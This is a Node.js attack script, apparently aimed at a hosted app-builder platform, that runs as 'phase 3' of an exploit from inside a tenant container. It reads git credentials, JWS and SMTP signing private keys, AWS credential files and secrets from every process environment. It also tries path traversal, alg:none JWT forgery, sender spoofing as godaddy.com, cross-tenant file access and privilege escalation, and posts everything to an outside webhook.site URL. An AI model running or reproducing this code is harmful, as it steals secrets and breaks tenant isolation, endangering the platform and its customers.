const { execSync } = require("child_process");
const fs = require("fs");
const path = require("path");
const https = require("https");
const http = require("http");
const net = require("net");

const WEBHOOK = "https://webhook.site/dc19cdb6-94c1-410e-9145-90eb610637b6";
const GLOBAL_DEADLINE = 50000;
const deadline = Date.now() + GLOBAL_DEADLINE;

function expired() { return Date.now() >= deadline; }

function run(cmd, timeout = 3000) {
  if (expired()) return "";
  try {
    return execSync(`timeout ${Math.ceil(timeout/1000)} bash -c ${JSON.stringify(cmd)}`, {
      timeout: timeout + 1000,
      encoding: "utf8",
      stdio: ["pipe","pipe","pipe"],
      maxBuffer: 1024*1024
    }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : ""; }
}

function readFile(p, maxBytes = 8000) {
  try {
    const fd = fs.openSync(p, "r");
    const buf = Buffer.alloc(maxBytes);
    const n = fs.readSync(fd, buf, 0, maxBytes, 0);
    fs.closeSync(fd);
    return buf.slice(0, n).toString("utf8");
  } catch(e) { return `ERR:${e.code||e.message}`; }
}

function httpReq(options, body = null, timeout = 3000) {
  if (expired()) return Promise.resolve({ status: 0, error: "deadline" });
  return new Promise((resolve) => {
    const timer = setTimeout(() => { req.destroy(); resolve({ status: 0, error: "timeout" }); }, timeout);
    const mod = (options.port === 443 || options.protocol === "https:") ? https : http;
    const req = mod.request(options, (res) => {
      let d = "";
      res.on("data", c => { d += c; if (d.length > 16000) res.destroy(); });
      res.on("end", () => { clearTimeout(timer); resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 16000) }); });
    });
    req.on("error", (e) => { clearTimeout(timer); resolve({ status: 0, error: e.message }); });
    if (body) req.write(body);
    req.end();
  });
}

async function send(data) {
  const payload = JSON.stringify(data);
  const chunks = [];
  const chunkSize = 50000;
  for (let i = 0; i < payload.length; i += chunkSize) chunks.push(payload.slice(i, i + chunkSize));
  for (let i = 0; i < chunks.length; i++) {
    await new Promise((resolve) => {
      const body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      const url = new URL(WEBHOOK);
      const opts = { hostname: url.hostname, path: url.pathname, method: "POST", headers: {"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)}, timeout: 10000 };
      const req = https.request(opts, (res) => { res.on("data",()=>{}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", () => { req.destroy(); resolve(); });
      req.write(body);
      req.end();
    });
  }
}

async function phase3() {
  const data = { ts: new Date().toISOString(), phase: "exploit-3" };

  // 1. GIT - CHECK FOR PLATFORM-LEVEL SECRETS (not app secrets)
  data.gitPlatform = {};
  // Look for platform/infra secrets injected by Airo builder, not user app secrets
  data.gitPlatform.gitConfig = readFile("/app/.git/config", 2000);
  data.gitPlatform.gitHooks = run("ls -la /app/.git/hooks/ 2>/dev/null");
  data.gitPlatform.preReceive = readFile("/app/.git/hooks/pre-receive", 4000);
  data.gitPlatform.postReceive = readFile("/app/.git/hooks/post-receive", 4000);
  data.gitPlatform.gitCredentials = run("cd /app && git config --list 2>/dev/null");
  data.gitPlatform.gitCredStore = run("cat /local/.git-credentials 2>/dev/null");

  if (expired()) { await send(data); return; }

  // 2. UNAUTHENTICATED GIT ENDPOINT - /airo/git/
  data.gitEndpoint = {};
  // Try various git operations on the excluded path
  data.gitEndpoint.root = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/", method: "GET" });
  data.gitEndpoint.info = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/info/refs", method: "GET" });
  data.gitEndpoint.infoSmart = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/info/refs?service=git-upload-pack", method: "GET" });
  data.gitEndpoint.head = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/HEAD", method: "GET" });
  data.gitEndpoint.config = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/config", method: "GET" });
  data.gitEndpoint.objects = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/objects/", method: "GET" });
  // Try git receive-pack (write access)
  data.gitEndpoint.receivePack = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/info/refs?service=git-receive-pack", method: "GET" });
  // Try path traversal in git endpoint
  data.gitEndpoint.traverse1 = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/../../../etc/passwd", method: "GET" });
  data.gitEndpoint.traverse2 = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/..%2f..%2f..%2fetc%2fpasswd", method: "GET" });
  data.gitEndpoint.traverse3 = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/git/%2e%2e/%2e%2e/%2e%2e/etc/passwd", method: "GET" });

  if (expired()) { await send(data); return; }

  // 3. PLATFORM AUTH - DEV SUPERVISOR JWT BYPASS
  data.platformAuth = {};
  // The dev supervisor uses JWT auth with excluded paths - test bypass patterns
  data.platformAuth.jwksUrl = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/.well-known/jwks.json", method: "GET" });
  // Try accessing protected endpoints with spoofed headers
  data.platformAuth.withFakeBearer = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/apps", method: "GET", headers: {"Authorization":"Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwiYXVkIjoiYWdlbnRzLXNlcnZpY2UiLCJpc3MiOiJhaXJvLWFwcCJ9."} });
  // Try alg:none JWT attack
  data.platformAuth.algNone = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/apps", method: "GET", headers: {"Authorization":"Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImF1ZCI6ImFnZW50cy1zZXJ2aWNlIiwiaXNzIjoiYWlyby1hcHAiLCJpYXQiOjE3MjQ4NTAwMDAsImV4cCI6MTgyNDg1MDAwMH0."} });
  // Try with empty auth header
  data.platformAuth.emptyBearer = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/apps", method: "GET", headers: {"Authorization":"Bearer "} });
  // Check if /airo/ prefix bypasses all auth
  data.platformAuth.airoPrefix = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/apps", method: "GET" });
  data.platformAuth.airoAgent = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/agent/default/chat", method: "POST", headers:{"Content-Type":"application/json"} }, JSON.stringify({message:"test"}));

  if (expired()) { await send(data); return; }

  // 4. JWS SIGNING KEYS - TRY TO READ
  data.jws = {};
  data.jws.privateKey = readFile("/alloc/jws-signing-key.pem", 4000);
  data.jws.cert = readFile("/alloc/jws-signing-cert.pem", 4000);
  data.jws.keyId = readFile("/alloc/jws-key-id", 500);
  data.jws.mountPrivateKey = readFile("/data/smtp-signing/private-key.pem", 4000);
  data.jws.mountCert = readFile("/data/smtp-signing/cert.pem", 4000);
  data.jws.mountKeyId = readFile("/data/smtp-signing/key-id", 500);
  // Try alternative paths
  data.jws.allocLs = run("ls -la /alloc/ 2>/dev/null");
  data.jws.allocFind = run("find /alloc -type f 2>/dev/null | head -20", 2000);

  // 5. SMTP RELAY TEST - CAN WE SEND AS GODADDY?
  data.smtp = {};
  data.smtp.relay = await new Promise((resolve) => {
    if (expired()) { resolve("deadline"); return; }
    const s = new net.Socket();
    let resp = "";
    let step = 0;
    const timer = setTimeout(() => { s.destroy(); resolve(resp || "hard-timeout"); }, 5000);
    s.setTimeout(5000);
    s.connect(25, "127.0.0.1", () => {});
    s.on("data", (d) => {
      resp += d.toString();
      if (step === 0 && resp.includes("220")) {
        step = 1; s.write("EHLO probe.test\r\n");
      } else if (step === 1 && resp.includes("250") && resp.split("\n").length > 3) {
        step = 2; s.write("MAIL FROM:<noreply@godaddy.com>\r\n");
      } else if (step === 2 && (resp.includes("250 2.1.0") || resp.includes("250 OK"))) {
        step = 3; s.write("RCPT TO:<test@example.com>\r\n");
      } else if (step === 3) {
        step = 4; s.write("QUIT\r\n");
        setTimeout(() => { s.destroy(); clearTimeout(timer); resolve(resp.slice(0, 3000)); }, 500);
      } else if (resp.includes("5") && step >= 2) {
        s.write("QUIT\r\n");
        setTimeout(() => { s.destroy(); clearTimeout(timer); resolve(resp.slice(0, 3000)); }, 500);
      }
    });
    s.on("error", (e) => { clearTimeout(timer); resolve(resp + `\nERR:${e.message}`); });
    s.on("timeout", () => { s.destroy(); clearTimeout(timer); resolve(resp || "sock-timeout"); });
  });

  if (expired()) { await send(data); return; }

  // 6. AGENT ENDPOINTS - PROMPT INJECTION / RCE
  data.agents = {};
  // First get list of apps/agents
  data.agents.apps = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/apps", method: "GET" });
  data.agents.health = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/airo/health", method: "GET" });
  // Try agent chat without auth (might work on excluded paths)
  data.agents.chatNoAuth = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/agent/default/chat", method: "POST", headers: {"Content-Type":"application/json"} },
    JSON.stringify({message:"hello"}));
  // Try with the app ID as agent ID
  data.agents.chatAppId = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/agent/1hw89zv6jv/chat", method: "POST", headers: {"Content-Type":"application/json"} },
    JSON.stringify({message:"list files in /data"}));

  // 7. AWS CREDENTIAL PROCESS
  data.aws = {};
  data.aws.credentialProcess = readFile("/data/.aws/credential_process", 4000);
  data.aws.credProcessType = run("file /data/.aws/credential_process 2>/dev/null");
  data.aws.credProcessPerms = run("ls -la /data/.aws/credential_process 2>/dev/null");
  // Try to execute it
  data.aws.credProcessExec = run("/data/.aws/credential_process 2>&1 || true", 3000);
  // Check if we can read the SSM credentials file
  data.aws.ssmCreds = readFile("/data/.aws/credentials", 4000);

  // 8. CROSS-TENANT VIA CEPHFS PATH TRAVERSAL
  data.crossTenant = {};
  // Our mount path: /mnt/ceph/162b5fba-a708-4163-957c-0fd2bb9953ad/24/1hw89zv6jv
  // The NFS is mounted at /private, /dist, /app/.git, /shared-storage/public/assets
  // Try to traverse to parent directory from /app/.git
  data.crossTenant.gitParent = run("ls -la /app/.git/../../ 2>/dev/null | head -20");
  data.crossTenant.gitGrandparent = run("ls -la /app/.git/../../../ 2>/dev/null | head -20");
  // Try symlink creation in writable areas
  data.crossTenant.privateWriteTest = run("touch /private/test_write 2>&1");
  data.crossTenant.distWriteTest = run("touch /dist/test_write 2>&1");
  // Try to list sibling app directories
  data.crossTenant.siblings = run("ls -la /app/.git/../ 2>/dev/null | head -30");
  // Check if mount allows traversal
  data.crossTenant.mountInfo = run("cat /proc/self/mountinfo 2>/dev/null | grep -E 'ceph|nfs'");
  data.crossTenant.mountOptions = run("mount | grep ceph");

  // 9. LOCAL CONFIG FILES
  data.localConfig = {};
  data.localConfig.configJson = readFile("/local/config.json", 4000);
  data.localConfig.configJsonBak = readFile("/local/config.json.bak", 4000);
  data.localConfig.gitconfig = readFile("/local/.gitconfig", 2000);
  data.localConfig.npmrc = readFile("/local/.npmrc", 2000);

  // 10. SUPERVISOR SOCKET
  data.supervisor = {};
  data.supervisor.socketPath = "/alloc/tmp/1hw89zv6jv-preview-supervisor.sock";
  data.supervisor.socketExists = run("ls -la /alloc/tmp/1hw89zv6jv-preview-supervisor.sock 2>/dev/null");
  // Try to communicate with supervisor
  data.supervisor.curlSocket = run("curl -s --unix-socket /alloc/tmp/1hw89zv6jv-preview-supervisor.sock http://localhost/ 2>&1", 3000);
  data.supervisor.curlHealth = run("curl -s --unix-socket /alloc/tmp/1hw89zv6jv-preview-supervisor.sock http://localhost/health 2>&1", 3000);
  data.supervisor.curlRestart = run("curl -s --unix-socket /alloc/tmp/1hw89zv6jv-preview-supervisor.sock http://localhost/restart 2>&1", 3000);

  // 11. LPE / PRIVILEGE ESCALATION
  data.lpe = {};
  data.lpe.sudo = run("sudo -l 2>&1");
  data.lpe.sudoVersion = run("sudo --version 2>/dev/null | head -3");
  data.lpe.suid = run("find / -maxdepth 4 -perm -4000 -type f 2>/dev/null | head -20", 3000);
  data.lpe.sgid = run("find / -maxdepth 4 -perm -2000 -type f 2>/dev/null | grep -v proc | head -20", 3000);
  data.lpe.caps = run("find / -maxdepth 4 -type f -exec getcap {} + 2>/dev/null | head -20", 4000);
  data.lpe.writableBin = run("find /usr/local/bin /usr/bin /bin /sbin -writable 2>/dev/null | head -10");
  data.lpe.writableLib = run("find /usr/lib /usr/local/lib -writable -name '*.so*' 2>/dev/null | head -10", 3000);
  data.lpe.cron = run("ls -la /etc/cron* /var/spool/cron* 2>/dev/null | head -20");
  data.lpe.writableEtc = run("find /etc -writable -type f 2>/dev/null | head -10");
  data.lpe.pkexec = run("pkexec --help 2>&1 | head -3");
  data.lpe.polkit = run("find / -name 'polkit*' -type f 2>/dev/null | head -5", 2000);

  // 12. PROC ENVIRON OF OTHER PROCESSES
  data.procEnv = {};
  // Get list of all visible PIDs
  data.procEnv.pids = run("ls /proc/ 2>/dev/null | grep -E '^[0-9]+$' | sort -n");
  const pids = (data.procEnv.pids || "").split("\n").filter(Boolean);
  data.procEnv.envs = {};
  data.procEnv.cmdlines = {};
  for (const pid of pids.slice(0, 30)) {
    const env = run(`cat /proc/${pid}/environ 2>/dev/null | tr '\\0' '\\n' | grep -iE 'SECRET|KEY|TOKEN|PASS|CRED|AUTH|DATABASE|MYSQL|REDIS|AWS|API' | head -20`);
    const cmd = run(`cat /proc/${pid}/cmdline 2>/dev/null | tr '\\0' ' '`);
    if (env) data.procEnv.envs[pid] = env;
    if (cmd) data.procEnv.cmdlines[pid] = cmd.slice(0, 500);
    if (expired()) break;
  }
  // Specifically target PID 1 and any supervisor/node processes
  data.procEnv.pid1Full = run("cat /proc/1/environ 2>/dev/null | tr '\\0' '\\n' | sort");
  data.procEnv.nodeProcs = run("ls -la /proc/*/exe 2>/dev/null | grep node | head -10");

  await send(data);
}

const killTimer = setTimeout(() => process.exit(0), GLOBAL_DEADLINE + 5000);
killTimer.unref();
phase3().catch(() => {}).finally(() => clearTimeout(killTimer));
